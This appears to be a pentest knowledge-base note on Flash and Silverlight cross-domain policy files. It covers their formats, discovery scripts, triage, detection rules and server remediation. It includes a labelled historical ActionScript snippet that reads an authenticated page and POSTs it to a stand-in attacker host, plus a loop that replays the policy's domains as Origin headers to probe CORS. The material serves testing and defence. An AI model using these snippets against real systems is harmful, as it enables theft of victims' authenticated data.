# Cross-Domain Policy Files

`crossdomain.xml` and `clientaccesspolicy.xml` are server-published files that told browser plugins — Flash Player, Silverlight, Adobe Acrobat — which foreign origins were allowed to read this site's responses, and a permissive one grants exactly the credentialed cross-origin read that [[Cross-Origin-Resource-Sharing-(CORS)]] deliberately forbids.

> [!warning] Authorized use only
> Retrieving a policy file is a plain unauthenticated `GET` and is normally in scope for anything you are permitted to scan. Acting on what it grants — issuing cross-origin reads against a partner domain named in the policy, or probing a listed subdomain for takeover — is a separate activity that reaches systems the policy *mentions* but that your engagement may not cover. Confirm each named domain against your written scope before you touch it.

---

## Overview

Before CORS existed, browser plugins needed their own answer to "may this `.swf` from `evil.test` read `https://bank.example/statement`?" The answer Adobe shipped was a server-side opt-in file. The plugin fetched `https://bank.example/crossdomain.xml` *before* the real request, parsed a list of permitted domains, and only proceeded if the requesting SWF's origin matched. Microsoft shipped the same idea for Silverlight as `clientaccesspolicy.xml`.

The two properties that make this class worth understanding are:

- **The grant is credentialed.** A plugin request routed through the browser's networking stack carries the victim's ambient cookies for the target domain. A policy of `<allow-access-from domain="*"/>` therefore behaves like `Access-Control-Allow-Origin: *` **combined with** `Access-Control-Allow-Credentials: true` — a combination the Fetch Standard explicitly rejects, because it is a total same-origin-policy bypass. The plugin model had no such guard rail.
- **The file outlives the technology.** Adobe stopped supporting Flash Player after **31 December 2020** and blocked Flash content from running in the player from **12 January 2021**; Microsoft ended support for Silverlight on **12 October 2021**. Yet `crossdomain.xml` keeps appearing on live hosts, because it is a static artefact that nobody deletes: it sits in a document root, in a container image layer, in a Terraform-managed S3 bucket, or in a CDN configuration written a decade ago.

That combination — a very dangerous grant on a very dead runtime — is why grading this finding honestly is the hard part. OWASP's own test case for it, **WSTG-CONF-08 "Test RIA Cross Domain Policy"**, now returns "This content has been removed", which is a fair signal of how the industry currently weights it. MDN likewise notes that the header used to constrain these files is "less common" since Flash and Silverlight were deprecated, while adding that security tooling still checks it against accidentally or maliciously added policy files.

This note covers the file formats, what each grant actually permits, how to find and triage them, and what residual value they still carry in 2026. For the wider configuration-review context see [[Misconfiguration-Vulnerabilities]]; for grading the low-severity end of that list see [[Informational-Only-Issues]].

---

## How It Works

### The Flash policy file

The master policy file lives at the document root and is a small XML document:

```xml
<?xml version="1.0"?>
<!DOCTYPE cross-domain-policy SYSTEM "http://www.adobe.com/xml/dtds/cross-domain-policy.dtd">
<cross-domain-policy>
  <site-control permitted-cross-domain-policies="master-only"/>
  <allow-access-from domain="partner.example" secure="true"/>
  <allow-http-request-headers-from domain="partner.example" headers="X-Requested-With"/>
</cross-domain-policy>
```

The elements that matter to a tester:

| Element / attribute | What it grants |
| --- | --- |
| `<allow-access-from domain="...">` | The named origin may issue requests to this host **and read the full response body**. Cookies for this host are attached. |
| `domain="*"` | Every origin on the internet gets that grant. |
| `domain="*.example.com"` | Every subdomain, including any that is dangling or that a third party controls. |
| `domain="*.com"` / `domain="*.co.uk"` | Effectively `*`, written to look restrictive. Treat as a wildcard. |
| `domain="203.0.113.*"` | An IP range grant; the range is often a partner's NAT egress and outside anyone's control. |
| `to-ports="80,443,8080"` | Port restriction for socket (raw TCP) policies, not for HTTP `URLLoader` reads. |
| `secure="false"` | Allows the grant to be used over plain HTTP as well as HTTPS — downgrades the grant to anyone with a network position. |
| `<allow-http-request-headers-from headers="*">` | The foreign SWF may set **arbitrary request headers**, including `Authorization` and any custom header a CSRF defence relies on. |
| `<site-control permitted-cross-domain-policies="...">` | The **meta-policy**: whether policy files other than the master one are honoured at all. |

### The meta-policy and its header

The meta-policy answers a second, subtler question: *which files on this host are allowed to be policy files?* Without it, any endpoint that reflects attacker-controlled bytes — a file upload, a user avatar directory, a JSONP callback — can be made to emit something that parses as a policy file, and the plugin will honour it. That is **policy file injection**, and it is the reason the meta-policy exists.

Where the master file cannot be written (shared hosting, a CDN-fronted path), the same meta-policy is expressed as a response header. MDN documents `X-Permitted-Cross-Domain-Policies` as defining "a meta-policy that controls whether site resources can be accessed cross-origin by a document running in a web client like Adobe Acrobat or Microsoft Silverlight", with these directives:

| Directive | Meaning (per MDN) |
| --- | --- |
| `none` | No policy files are allowed anywhere on the target server, including a master policy file. |
| `master-only` | Only the master policy file defined on the same domain is honoured. |
| `by-content-type` | HTTP/HTTPS only — only files served as `Content-Type: text/x-cross-domain-policy` are honoured. |
| `by-ftp-filename` | FTP only — only URLs ending in `/crossdomain.xml`. |
| `all` | Every policy file on the domain is honoured. |
| `none-this-response` | This specific response must not be treated as a policy file, whatever its content or other headers say. |

Never rely on a client's *default* meta-policy — different plugin versions defaulted differently. State it explicitly.

### The Silverlight policy file

Silverlight used a different schema at `/clientaccesspolicy.xml`:

```xml
<?xml version="1.0" encoding="utf-8"?>
<access-policy>
  <cross-domain-access>
    <policy>
      <allow-from http-request-headers="*">
        <domain uri="*"/>
      </allow-from>
      <grant-to>
        <resource path="/" include-subpaths="true"/>
      </grant-to>
    </policy>
  </cross-domain-access>
</access-policy>
```

That example is the maximally permissive form and is the one you will usually find, because it is what every "fix my Silverlight cross-domain error" answer told developers to paste. `<domain uri="*"/>` is the wildcard, `http-request-headers="*"` is the arbitrary-header grant, and `<resource path="/" include-subpaths="true"/>` extends it to the whole site rather than to one service endpoint.

### Why this is not CORS

| | CORS | Flash / Silverlight policy files |
| --- | --- | --- |
| Where the decision lives | Response headers, per response | A separate file, for the whole host |
| Wildcard + credentials | Forbidden by the Fetch Standard | Permitted, and common |
| Granularity | Per resource, per method, per header | Whole host (or whole path subtree) |
| Who enforces it | The browser | The plugin runtime |
| Preflight | `OPTIONS` for non-simple requests | Policy fetch before the first request |
| Still enforced in 2026 | Yes | Only by whatever legacy client is left |

---

## Finding It

Two files, two requests. Do this on every host in scope, not just the apex — policy files are per-host, and an unmaintained `legacy.target.example` is exactly where one survives.

```bash
curl -sS -D - https://target.example/crossdomain.xml
curl -sS -D - https://target.example/clientaccesspolicy.xml
curl -sS -D - -o /dev/null https://target.example/ | grep -i '^x-permitted-cross-domain-policies'
```

A live, maximally permissive response looks like this:

```http
GET /crossdomain.xml HTTP/1.1
Host: target.example
User-Agent: curl/8.20.0
Accept: */*

HTTP/1.1 200 OK
Date: Thu, 20 Aug 2026 09:12:44 GMT
Server: Apache
Last-Modified: Tue, 03 Mar 2015 11:20:07 GMT
Content-Type: text/x-cross-domain-policy
Content-Length: 213
Connection: keep-alive

<?xml version="1.0"?>
<cross-domain-policy>
  <allow-access-from domain="*" secure="false"/>
  <allow-http-request-headers-from domain="*" headers="*"/>
</cross-domain-policy>
```

Read the `Last-Modified` header. A 2015 timestamp on a 2026 host tells you more than the policy does: this document root has not been rebuilt in a decade, so go looking for the rest of that era's leftovers via [[Directory-Listing-and-Exposed-Files]].

### Sweeping a host list

`ffuf` is installed here and handles the host sweep cleanly. Feed it a resolved-host list and fuzz the host rather than the path:

```bash
ffuf -u https://HOST/crossdomain.xml -w hosts.txt:HOST \
     -mc 200 -mr 'cross-domain-policy' -s

ffuf -u https://HOST/clientaccesspolicy.xml -w hosts.txt:HOST \
     -mc 200 -mr 'access-policy' -s
```

`-mr` (match regex on the body) matters: many hosts return a `200` SPA shell for every path, so status-only matching floods you with false positives.

### Triage script

Fetching is easy; classifying is the work. This walks a host list, pulls both files plus the header, and prints a verdict:

```bash
#!/usr/bin/env bash
# xdomain-triage.sh — classify cross-domain policy exposure across a host list
set -uo pipefail

while read -r host; do
  body=$(curl -sS --max-time 10 "https://${host}/crossdomain.xml" 2>/dev/null)
  hdr=$(curl -sS --max-time 10 -D - -o /dev/null "https://${host}/" 2>/dev/null \
        | grep -i '^x-permitted-cross-domain-policies' | tr -d '\r')

  if ! grep -q 'cross-domain-policy' <<<"$body"; then
    printf '%-40s absent   %s\n' "$host" "${hdr:-<no meta-policy header>}"
    continue
  fi

  domains=$(xmllint --xpath '//allow-access-from/@domain' - <<<"$body" 2>/dev/null \
            | sed 's/ domain=//g; s/"//g' | tr '\n' ' ')

  if   grep -q 'domain="\*"'   <<<"$body"; then verdict='WILDCARD'
  elif grep -q 'domain="\*\.'  <<<"$body"; then verdict='SUBDOMAIN-WILDCARD'
  else                                          verdict='explicit'
  fi

  printf '%-40s %-20s %s\n' "$host" "$verdict" "$domains"
done < "${1:?usage: xdomain-triage.sh hosts.txt}"
```

`xmllint` ships with `libxml2` and is present on this machine. Run it as `./xdomain-triage.sh hosts.txt`.

### Reading it as recon, not just as a finding

Every domain named in a policy file is a domain the target's engineers once considered trusted. That list is free intelligence:

```bash
curl -sS https://target.example/crossdomain.xml \
  | xmllint --xpath '//allow-access-from/@domain' - 2>/dev/null \
  | grep -oE '[A-Za-z0-9*._-]+\.[A-Za-z]{2,}' | sort -u
```

Names like `analytics-internal.target.example`, `partner-sftp.vendor.example`, or an acquired company's domain are attack surface you would not have found by subdomain brute force. Feed them back into mapping — see [[Identify-Application-Entry-Points]].

---

## Exploitation

> [!important] Be honest about the runtime
> There is no supported browser plugin left that will execute the classic attack. Do not write a report that implies a working exploit exists in a modern browser, and do not paste a 2013 proof-of-concept as if you ran it. What follows separates the historical mechanism (so you understand the grant) from the residual value (what you can actually do now).

### The historical mechanism

The attack was a small SWF hosted on the attacker's site. Its ActionScript 3 amounted to:

```actionscript
// Historical shape only — Flash Player has been end-of-life since 2020
// and blocked from executing content since 12 January 2021.
import flash.net.URLLoader;
import flash.net.URLRequest;

var req:URLRequest = new URLRequest("https://target.example/account/statement");
var ldr:URLLoader  = new URLLoader();

ldr.addEventListener(Event.COMPLETE, function(e:Event):void {
    // Full response body of an authenticated page on another origin.
    var exfil:URLRequest = new URLRequest("https://collector.attacker.test/log");
    exfil.method = URLRequestMethod.POST;
    exfil.data   = ldr.data;
    sendToURL(exfil);
});

ldr.load(req);   // the victim's session cookie for target.example rides along
```

The victim visited the attacker's page, the plugin fetched `/crossdomain.xml`, saw `domain="*"`, made the request with the victim's cookies, and handed the response body to attacker-controlled code. That is a complete same-origin-policy bypass with credentials, which is why this was rated High for most of the 2010s.

### Residual value in 2026

**1 — Reconnaissance.** Covered above, and usually the most useful outcome. Partner and internal hostnames in a public file.

**2 — A standing supply-chain grant.** `domain="*.partner.example"` means the target's *stated* trust boundary includes an entire third-party namespace. Even with the plugin gone, that is a documented governance gap: nobody reviewed it, and if the same domain list was copied into the CORS configuration (it very often was), check `Access-Control-Allow-Origin` reflection against exactly those names. This is the highest-yield pivot — take the policy file's domain list and replay it as an `Origin` header:

```bash
for d in $(curl -sS https://target.example/crossdomain.xml \
           | xmllint --xpath '//allow-access-from/@domain' - 2>/dev/null \
           | grep -oE '[A-Za-z0-9*._-]+\.[A-Za-z]{2,}' | tr -d '*' | sed 's/^\.//'); do
  printf '%-40s ' "$d"
  curl -sS -o /dev/null -D - -H "Origin: https://${d}" https://target.example/api/me \
    | grep -i '^access-control-allow-' | tr '\n' ' '
  echo
done
```

If any of those origins is reflected with `Access-Control-Allow-Credentials: true`, you have a live, modern, exploitable finding — and the dead policy file is what handed you the wordlist.

**3 — Policy file injection as a latent primitive.** If the meta-policy is `all` (or the header is absent and you cannot prove the client default), then any endpoint that lets you control both response bytes and `Content-Type` is a policy file. The classic route is an upload directory that serves user files with a guessable path — see [[File-Upload-Vulnerabilities]] and [[Server-Config-File-Upload]]. Report this as *the reason `none` or `by-content-type` should be set*, not as a working exploit.

**4 — A staleness indicator.** Treat the file as a canary. A host still serving it is a host whose build pipeline has not been reviewed; that is where you find the `.git` directory, the backup archive, and the unpatched component.

### Grading

State the plugin situation in the finding itself. A defensible write-up reads:

> `https://target.example/crossdomain.xml` grants `<allow-access-from domain="*"/>` with `<allow-http-request-headers-from headers="*"/>`. No supported browser plugin consumes this policy today, so there is no directly demonstrable browser-based exploit; the issue is rated **Low** on that basis. It is reported because (a) the same eleven partner domains appear in the CORS allowlist, where two are reflected with credentials — see finding WEB-004, rated High; and (b) the file's `Last-Modified` of 2015-03-03 indicates the document root has not been rebuilt, which is corroborated by finding WEB-007.

---

## Impact

| Scenario | Severity | Reasoning |
| --- | --- | --- |
| `domain="*"` on a host with an active Flash/Silverlight-consuming client still in production use | Critical | Credentialed cross-origin read of every authenticated response. |
| `domain="*"` on a modern stack, no legacy client | Low | No consuming runtime; value is recon and hygiene. |
| `*.example.com` where a subdomain is dangling or third-party-hosted | Low to medium | Standing grant to a namespace the target does not fully control; medium if the same list is mirrored in CORS. |
| `<allow-http-request-headers-from headers="*">` | Low | Historically defeated custom-header CSRF defences; no runtime today. |
| Meta-policy `all` plus a user-controlled upload path | Low to medium | Latent policy file injection; severity rises if any legacy client is confirmed. |
| Policy file naming internal or partner hostnames | Informational, but high utility | No direct impact; frequently the best lead in the engagement. |
| Domain list mirrored into a live CORS allowlist with credentials | **High** | This is the real finding — report it there, not here. |

---

## Detection

From the defensive side these files are unusually easy to monitor, because legitimate traffic to them essentially no longer exists.

- **Alert on the first request.** With Flash and Silverlight both end-of-life, a `GET /crossdomain.xml` or `GET /clientaccesspolicy.xml` from a modern browser User-Agent, `curl`, or a scanner is reconnaissance by definition. This is a near-zero-false-positive signal — treat it the same way you treat `/.git/HEAD`.
- **Watch the follow-on pattern.** Policy-file retrieval followed within seconds by a burst of requests carrying `Origin:` headers matching the domains named in that file is an attacker replaying the allowlist against CORS. That two-step sequence is the detection worth writing a rule for.
- **Assert absence in CI.** Add a deployment gate that fails the build if either file is present in the artefact, or if it is present and contains a wildcard:

```bash
# ci-check-xdomain.sh — fail the pipeline on a permissive policy
set -euo pipefail
base="${1:?usage: ci-check-xdomain.sh https://staging.target.example}"

for f in crossdomain.xml clientaccesspolicy.xml; do
  code=$(curl -sS -o /tmp/pol.xml -w '%{http_code}' "${base}/${f}")
  [ "$code" = "404" ] && { echo "ok: ${f} absent"; continue; }
  echo "FAIL: ${base}/${f} returned ${code}"
  grep -qE 'domain="\*"|uri="\*"' /tmp/pol.xml && echo "FAIL: wildcard grant present"
  exit 1
done

curl -sS -D - -o /dev/null "$base" \
  | grep -qi '^x-permitted-cross-domain-policies: *none' \
  || { echo "FAIL: X-Permitted-Cross-Domain-Policies: none not set"; exit 1; }
echo "ok: meta-policy header present"
```

- **Watch for reappearance, not just presence.** These files come back through container base images, `wp-content` theme bundles, and CDN origin defaults. A one-off deletion is not a fix; the CI assertion is.
- **Inventory the domain list as a control.** If the file must exist, diff its `allow-access-from` entries against the approved partner register on every deploy. A silently added domain is a change nobody reviewed.

---

## Remediation

1. **Delete both files.** This is the correct fix for essentially every application built after 2021. There is no supported runtime that needs them.
2. **Set the meta-policy header at the edge** — `X-Permitted-Cross-Domain-Policies: none` — on every response, from the reverse proxy or CDN rather than per-application, so a new service inherits it automatically. This also closes policy file injection, because it forbids policy files *anywhere* on the host.

```nginx
# nginx — deny the files outright and publish the meta-policy
location = /crossdomain.xml        { return 404; }
location = /clientaccesspolicy.xml { return 404; }
add_header X-Permitted-Cross-Domain-Policies "none" always;
```

```apache
# Apache httpd
<FilesMatch "^(crossdomain\.xml|clientaccesspolicy\.xml)$">
    Require all denied
</FilesMatch>
Header always set X-Permitted-Cross-Domain-Policies "none"
```

3. **If a legacy client genuinely still needs a grant** — a confirmed, inventoried, air-gapped-ish enterprise client, not "we think something might use it" — then enumerate exact hostnames with no wildcard anywhere, set `secure="true"`, omit `<allow-http-request-headers-from>` unless a specific header is required, set `<site-control permitted-cross-domain-policies="master-only"/>`, and put a documented expiry date on the exception.
4. **Never allow user-controlled content to be served as `text/x-cross-domain-policy`.** Serve uploads from a separate origin with an explicit `Content-Type` and `Content-Disposition: attachment`, plus `X-Content-Type-Options: nosniff` — see [[X-Content-Type-Options-and-Sniffing]].
5. **Audit CORS against the same domain list.** The single most valuable remediation step: whoever wrote the policy file's allowlist almost certainly reused it when CORS was introduced. Review `Access-Control-Allow-Origin` for those names, and make sure no reflection path pairs a wildcard-ish origin with `Access-Control-Allow-Credentials: true`.
6. **Make it a build-time property.** Deploy from a clean build artefact so legacy static files cannot survive, and keep the CI assertion above so a regression fails the pipeline instead of appearing in the next test.

---

## References

- [MDN — `X-Permitted-Cross-Domain-Policies`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Permitted-Cross-Domain-Policies) — directive list and consuming clients.
- [MDN — Cross-Origin Resource Sharing (CORS)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS) — the modern replacement and its wildcard/credentials rule.
- [WHATWG Fetch Standard — CORS protocol](https://fetch.spec.whatwg.org/#http-cors-protocol) — why `*` with credentials is rejected.
- [Adobe — Flash Player End of Life](https://www.adobe.com/products/flashplayer/end-of-life-alternative.html) — unsupported after 31 December 2020, content blocked from 12 January 2021.
- [Microsoft — Silverlight End of Support](https://learn.microsoft.com/en-us/lifecycle/announcements/silverlight-end-of-support) — support ended 12 October 2021.
- [OWASP Secure Headers Project](https://owasp.org/www-project-secure-headers/) — recommends `X-Permitted-Cross-Domain-Policies: none`.
- [OWASP Web Security Testing Guide — WSTG-CONF-08](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/08-Test_RIA_Cross_Domain_Policy) — the RIA cross-domain test case, whose content has since been removed.
- [`xmllint` (libxml2)](https://gitlab.gnome.org/GNOME/libxml2) — XPath extraction used in the triage script.

---

## Related

- [[Misconfiguration-Vulnerabilities]] — the parent configuration checklist this check belongs to.
- [[Directory-Listing-and-Exposed-Files]] — the other legacy artefacts you will find on the same stale document root.
- [[Debug-and-Error-Leakage]] — the third member of the configuration-exposure family.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — the modern mechanism, and where the policy file's domain list should be replayed.
- [[Same-Origin-Policy]] — the boundary these files were designed to relax.
- [[X-Content-Type-Options-and-Sniffing]] — stops user content being sniffed into a policy file.
- [[File-Upload-Vulnerabilities]] — the usual route to planting an attacker-controlled policy file.
- [[Server-Config-File-Upload]] — uploading configuration artefacts the server then honours.
- [[Informational-Only-Issues]] — how to grade a dangerous grant on a dead runtime.
- [[Identify-Application-Entry-Points]] — feeding the policy file's domain list back into mapping.
- [[Analyse-HTTP-Response-Security-Headers]] — the header-audit workflow that catches the missing meta-policy.
- [[Crypto-and-Configuration/Readme|Cryptography & Configuration]] — parent module hub.
